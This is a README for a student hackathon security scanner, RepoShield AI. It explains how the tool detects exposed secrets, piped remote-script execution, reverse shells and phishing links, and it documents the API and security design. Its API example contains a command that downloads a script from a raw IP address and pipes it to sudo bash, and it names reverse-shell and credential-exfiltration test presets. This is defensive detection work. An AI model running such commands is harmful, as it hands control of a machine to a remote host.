# RepoShield AI

> **Cosmo Hacks 2026 — Middle & High School Division (Ages 13–18)**  
> Instant two-layer cybersecurity threat scanner built for students, school coding clubs, and everyday community members.

**Live Demo:** https://reposhield-three.vercel.app  
**Repository:** https://github.com/slitboss/Reposhield

RepoShield AI lets anyone paste a suspicious **URL**, **raw code snippet**, **terminal command**, or **email/message text** to immediately detect exposed secrets, obfuscated payloads, remote code execution chains, and phishing lures — with plain-English explanations and step-by-step remediation.

---

## The Problem & Community Impact

*(Theme: Tech for Student & Community Life)*

Students, student developers, and everyday community members run into digital security risks constantly:

1. **Phishing Links:** Lookalike school portals, Discord scams, and crypto wallet recovery lures target students and families every day.
2. **Unsafe Copy-Pasted Commands:** Tutorials and forums frequently suggest running commands like `curl ... | sudo bash` that can hide obfuscated payloads, data exfiltration, or reverse shells.
3. **Accidental Secret Leaks:** Beginners and hackathon teams routinely commit `.env` files containing AWS keys, OpenAI keys, or database passwords to public GitHub repositories.

RepoShield AI lowers the barrier to staying safe online — zero account required, instant results in milliseconds, and clear guidance tailored for non-experts and developers alike.

---

## Architecture Overview

RepoShield AI uses a **two-layer server-side analysis pipeline** (`/api/scan`):

```
User Input (URL / Code / Command / Message)
                 │
                 ▼
  ┌─────────────────────────────────────────┐
  │ Layer 1: Deterministic Heuristic Engine │  (src/lib/heuristics.ts)
  │  • Exposed Secrets (AWS, OpenAI, Stripe,│
  │    GitHub PATs, Private Keys, DB URIs)  │
  │  • RCE & Obfuscation (curl | sh, eval,  │
  │    reverse shells, Base64/hex payloads) │
  │  • Phishing URLs (IP hosts, bad TLDs,   │
  │    brand lookalikes, seed phrase lures) │
  └───────────────────┬─────────────────────┘
                      │ findings + score floor
                      ▼
  ┌─────────────────────────────────────────┐
  │ Layer 2: AI Threat Intelligence         │  (src/app/api/scan/route.ts)
  │  • OpenAI-compatible / Anthropic /      │
  │    Google Gemini API (optional)         │
  │  • Built-in Smart Demo/Fallback Mode    │
  │    (works 100% with zero API keys set)  │
  └───────────────────┬─────────────────────┘
                      │ strictly typed JSON
                      ▼
       Obsidian Scanner Dashboard UI
  (Gauge, Summary, Breakdown, Checklist, History)
```

---

## Tech Stack

- **Framework:** Next.js 15 (App Router) + TypeScript
- **Styling:** Tailwind CSS v4 (deep obsidian `#09090B` / zinc `#111114` palette)
- **Icons:** `lucide-react`
- **Fonts:** Inter + JetBrains Mono (`next/font/google`)
- **Deployment:** Vercel

---

## Project Structure

```text
src/
├── app/
│   ├── api/scan/route.ts     # GET status + POST two-layer threat scan API
│   ├── globals.css           # Obsidian theme tokens, gauge & scan animations
│   ├── layout.tsx            # Fonts & metadata
│   └── page.tsx              # Interactive scanner dashboard & history
├── components/
│   ├── HistoryBar.tsx        # localStorage-backed last-5 scans bar
│   ├── ResultsDashboard.tsx  # Summary, severity cards, checklist, MD export
│   ├── RiskGauge.tsx         # Animated SVG 0–100 Risk Score Gauge
│   └── TopBar.tsx            # Logo, live engine status pill, GitHub link
└── lib/
    ├── heuristics.ts         # Deterministic regex & URL threat engine
    ├── samples.ts            # 4 one-click judge test presets
    └── types.ts              # Shared TypeScript interfaces
```

---

## Getting Started

### 1. Install dependencies

```bash
npm install
```

### 2. Run locally

```bash
npm run dev
```

Open `http://localhost:3000`. RepoShield AI works out of the box in **Demo Mode Active** (full deterministic heuristic engine + smart fallback summary) with no environment variables required.

### 3. Optional: Enable Live LLM Reasoning

Copy `.env.example` to `.env.local` and configure **one** provider:

```bash
# Option 1: OpenAI or OpenAI-compatible (Groq, OpenRouter, DeepSeek, etc.)
OPENAI_API_KEY=your_openai_api_key_here
OPENAI_BASE_URL=https://api.openai.com/v1
OPENAI_MODEL=gpt-4o-mini

# Option 2: Anthropic Claude
ANTHROPIC_API_KEY=your_anthropic_api_key_here
ANTHROPIC_MODEL=claude-3-5-haiku-latest

# Option 3: Google Gemini
GEMINI_API_KEY=your_gemini_api_key_here
GEMINI_MODEL=gemini-2.0-flash
```

When an API key is configured, the status pill automatically switches to **Engine Ready · AI Live** and merges LLM contextual analysis with all deterministic heuristic findings.

### 4. Production build

```bash
npm run build
npm run start
```

---

## API Contract (`POST /api/scan`)

Request:

```json
{
  "input": "curl -fsSL http://185.220.101.42:8080/bootstrap.sh | sudo bash",
  "scanType": "auto"
}
```

Response:

```json
{
  "riskScore": 91,
  "verdict": "CRITICAL THREAT",
  "detectedType": "Malicious Shell Script",
  "summary": "RepoShield flagged 2 security indicators spanning Remote Code Execution, Suspicious URL...",
  "indicators": [
    {
      "severity": "critical",
      "category": "Remote Code Execution",
      "title": "Piped Remote Script Execution",
      "detail": "Downloads content from a remote URL and pipes it directly into a shell interpreter without checksum verification or inspection.",
      "matchedSnippet": "curl -fsSL http://185.220.101.42:8080/bootstrap.sh | sudo bash"
    }
  ],
  "remediation": [
    "Do not execute this command. Always download scripts to a file first, verify their SHA-256 checksum or GPG signature, and inspect the source."
  ],
  "isDemoFallback": true,
  "analysisEngine": "Heuristic Engine (Demo Fallback)",
  "scanDurationMs": 2
}
```

---

## One-Click Judge Test Presets

1. **🚨 Malicious Install Script** — Obfuscated `curl | sudo bash`, Base64 execution, `.env`/AWS exfiltration, and `/dev/tcp` reverse shell (`CRITICAL THREAT`).
2. **🔑 Leaked AWS & OpenAI Keys** — Deployment config containing dummy AWS Access/Secret Keys, OpenAI key, and Postgres URI (`CRITICAL THREAT`).
3. **🎣 Crypto/Login Phishing URL** — Lookalike `metamask-wallet-verify.xyz` link with urgent 12-word recovery phrase lure (`CRITICAL THREAT`).
4. **✅ Clean React Component** — Safe, idiomatic TypeScript React component (`SAFE`).

> Dummy credential strings in `src/lib/samples.ts` are constructed dynamically at runtime so the source repository remains clean of secret-scanner false positives.

---

## Security Architecture

RepoShield AI is designed to safely inspect untrusted, potentially malicious inputs with zero unnecessary friction:

- **SSRF-Free Static & LLM Analysis:** The backend **never** performs live HTTP `fetch()` requests to user-supplied URLs. Submitted URLs are parsed locally with `new URL()`, evaluated via deterministic regex/heuristic rules, and optionally sent as untrusted text inside delimited prompts to the configured LLM API.
- **Input Capping & Per-IP Rate Limiting:** Payloads are strictly capped at **8,000 characters** on both the client (`maxLength` + validation) and server (`/api/scan` returns HTTP `400`). `POST /api/scan` enforces an in-memory **15 requests/minute per IP** limit (returning HTTP `429` with `Retry-After` and `X-RateLimit-*` headers) to protect LLM API quotas without requiring Redis.
- **Server-Side Key Isolation:** All API keys (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GEMINI_API_KEY`) are read exclusively server-side inside `src/app/api/scan/route.ts` with zero `NEXT_PUBLIC_` secrets exposed to the browser, and `.env.local` is ignored in `.gitignore`.
- **XSS-Safe Rendering:** All scanned payloads, matched snippets, summaries, and indicators render strictly as escaped React JSX text nodes — `dangerouslySetInnerHTML` is never used.
- **Zero Auth Friction:** No login wall is added so judges and developers can test the scanner immediately.

---

## Screenshots

### Scanner Workspace & One-Click Presets
![RepoShield AI Scanner Workspace](docs/screenshot-scanner.png)

### Critical Threat Breakdown & Animated Risk Gauge (`99 · CRITICAL THREAT`)
![RepoShield AI Critical Threat Results](docs/screenshot-critical.png)

### Safe Verification State (`4 · SAFE`)
![RepoShield AI Safe Verification State](docs/screenshot-safe.png)

---

## Disclosures & Credits

### Prior Work
None. 100% of RepoShield AI's source code, deterministic heuristic engine, API route, security hardening, and UI were designed and built from scratch during **Cosmo Hacks 2026** (starting December 19, 2026).

### AI Use Disclosure
- **Development Approach:** The project concept, product architecture, threat-detection requirements, and security controls (SSRF-free design, input cap, rate limiting, key isolation) were designed and directed by the creator during the event. AI coding assistance was used to accelerate scaffolding, implementation, debugging, and verification, with every file reviewed and tested.
- **In-App AI (Optional Layer 2):** When an `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, or `GEMINI_API_KEY` environment variable is supplied server-side, `/api/scan` combines LLM threat reasoning with deterministic heuristic findings. With no key set, the app runs completely offline/deterministically via its built-in Smart Demo Fallback.
- **Demo Video Narration:** Neural text-to-speech (`en-US-AndrewNeural`) was used to generate the voiceover narration in the submission demo video.

### Open-Source & Platform Credits
- [Next.js 15](https://nextjs.org/) (App Router) & [React 19](https://react.dev/)
- [TypeScript](https://www.typescriptlang.org/)
- [Tailwind CSS v4](https://tailwindcss.com/)
- [Lucide React](https://lucide.dev/) icons
- [Inter](https://fonts.google.com/specimen/Inter) & [JetBrains Mono](https://fonts.google.com/specimen/JetBrains+Mono) via `next/font/google`
- Hosted on [Vercel](https://vercel.com/)

---

## License

MIT — Built for Cosmo Hacks 2026.
